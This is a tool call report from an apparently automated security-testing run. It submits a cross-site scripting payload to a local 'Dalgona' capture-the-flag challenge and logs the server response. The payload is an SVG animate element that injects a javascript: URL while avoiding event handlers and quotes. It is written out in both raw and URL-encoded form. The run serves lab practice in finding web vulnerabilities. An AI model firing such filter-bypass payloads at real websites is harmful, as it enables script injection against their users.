# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: xss_svg_animate_no_on_no_quote
- **Call ID**: 3EKxddNTkBk8rVeQk7jN4gn5JlW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: alert
method: POST
post-params: solution=<svg><animate href=#to attributeName=href values=javascript:alert(XSS) /><a id=to>click</a></svg>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/xss25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32785/xss25)
[info] request packet (394 bytes):
POST /xss25 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 148
Content-Type: application/x-www-form-urlencoded

solution=%3Csvg%3E%3Canimate+href%3D%23to+attributeName%3Dhref+values%3Djavascript%3Aalert%28XSS%29+%2F%3E%3Ca+id%3Dto%3Eclick%3C%2Fa%3E%3C%2Fsvg%3E
[info] remote 127.0.0.1:32785 is open
[info] dns: 189ns, connect: 335.505µs, server: 3.823085ms, total: 5.208217ms
[info] response: HTTP/1.0 200 OK (body size: 827)
[info] request packet [size:394] saved to /home/djx/yakit-projects/temp/http-request-232877788.txt
[info] response packet [size:982] saved to /home/djx/yakit-projects/temp/http-response-4050264039.txt
[info] response packet (982 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:05:50 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: alert
``````````

## STDERR

(empty)
